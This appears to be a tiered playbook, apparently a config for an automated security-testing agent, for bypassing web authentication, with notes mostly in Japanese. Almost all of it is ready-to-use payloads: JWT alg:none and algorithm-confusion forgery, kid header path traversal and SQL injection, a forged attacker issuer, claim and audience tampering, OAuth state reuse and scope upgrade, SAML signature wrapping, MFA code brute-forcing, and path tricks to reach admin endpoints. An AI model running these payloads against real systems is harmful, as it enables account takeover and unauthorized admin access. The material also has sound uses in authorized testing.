---
type: auth_bypass
max_iterations: 4
---

# Auth Bypass Refinement Strategy

## Tier 1: Canonical JWT Forgery

```
# alg:none
HEADER  = base64url('{"alg":"none","typ":"JWT"}')
PAYLOAD = base64url('{"sub":"attacker","admin":true}')
TOKEN   = HEADER + "." + PAYLOAD + "."

# Drop signature only
<original_token_minus_third_segment>.

# Empty signature with alg preserved
<header>.<payload>.
```

**成功条件**: oracle signal-a (alg_none_accepted)。
**次 tier トリガー**: status 401 + body に `invalid signature|unsupported alg`。

## Tier 2: Algorithm Confusion / Key Substitution

```
# RS256 → HS256: sign with the public key as HMAC secret
PUBKEY = open("server_public.pem","rb").read()
TOKEN  = jwt.encode({"admin":True}, PUBKEY, algorithm="HS256")

# HS256 with empty / null / well-known key
TOKEN = jwt.encode({"admin":True}, b"", algorithm="HS256")
TOKEN = jwt.encode({"admin":True}, b"secret", algorithm="HS256")  # default
TOKEN = jwt.encode({"admin":True}, b"\x00"*32, algorithm="HS256")

# kid header injection (path traversal / SQLi)
HEADER = {"alg":"HS256","kid":"../../../../dev/null"}
HEADER = {"alg":"HS256","kid":"x' UNION SELECT 'secret'--"}
```

**成功条件**: oracle signal-b (rs256_hs256_confusion) or signal-c (kid_injection)。
**次 tier トリガー**: 全 key candidate で 401。

## Tier 3: Claim / Audience / Scope Manipulation

```
# Claim shape variation
{"role":"admin"}  →  {"roles":["admin"]}
                  →  {"permissions":["admin"]}
                  →  {"groups":["administrators"]}
                  →  {"isAdmin":true}
                  →  {"is_staff":true}

# Audience confusion (token issued for service A, replayed at service B)
{"aud":"public-api"}  →  {"aud":"admin-api"}
{"aud":["public","admin"]}  # array trick

# Issuer override
{"iss":"https://attacker.example.com/oidc/"}

# Expiration / nbf removal
delete exp / iat / nbf claims

# sub injection
{"sub":"admin","sub":"attacker"}  # duplicate keys, parser-dependent
```

**成功条件**: oracle signal-i1 (jwt_decoded_but_not_authorized) が confirmed に転じる。
**次 tier トリガー**: 401 vs 403 の区別が不明。

## Tier 4: Protocol-level Bypass (OAuth / SAML / MFA / Path)

```
# OAuth state reuse / removal
- /callback?code=<used_code>&state=<reused_state>
- /callback?code=<code>  (state なし)

# OAuth scope upgrade
POST /oauth/token  scope=admin (request body に追加)

# SAML XSW (SAMLRaider / python3-saml)
- 署名済み Assertion を wrap, 内側に NameID="admin" を挿入

# MFA bypass
- /api/admin (MFA 前のセッションで直接アクセス)
- POST /mfa/verify  code=000000  (rate limit 内で brute force)

# Path-based bypass
GET /admin/../api/me
GET /;/admin
GET //admin
GET /admin?  / /admin#  / /admin%20
GET /Admin (case)
GET /admin/  (trailing slash difference)
GET /admin (with X-Original-URL: /admin, X-Rewrite-URL: /admin headers)
```

**成功条件**: oracle signal-d (oauth_state_reuse) / signal-e (saml_signature_wrapping) / または別 endpoint で privileged data。
**尽きたら**: refuted_with_all_tiers + defense analysis。

## Tier Priority Rules

- **alg_none_rejected (r1)** → Tier 2 (algorithm confusion)
- **jwt_library_validates (r2)** → Tier 3 (claim shape) — 署名ではなく authz が問題かも
- **oauth_state_enforced (r3)** → Tier 4 (MFA / path)
- **jwt_decoded_but_not_authorized (i1)** → Tier 3 (claim shape variation)
- **oauth_scope_confusion (i2)** → Tier 4 (scope upgrade)
- **mfa_bypass_candidate (i3)** → Tier 4 (MFA bypass) を直接

## メモ

- JWT debugger (jwt.io) でローカル検証してから送信
- baseline (unprivileged) と forged の status code の差を必ず確認
- false positive 排除: 同じ forged token を 2 回送って 2 回成功すること
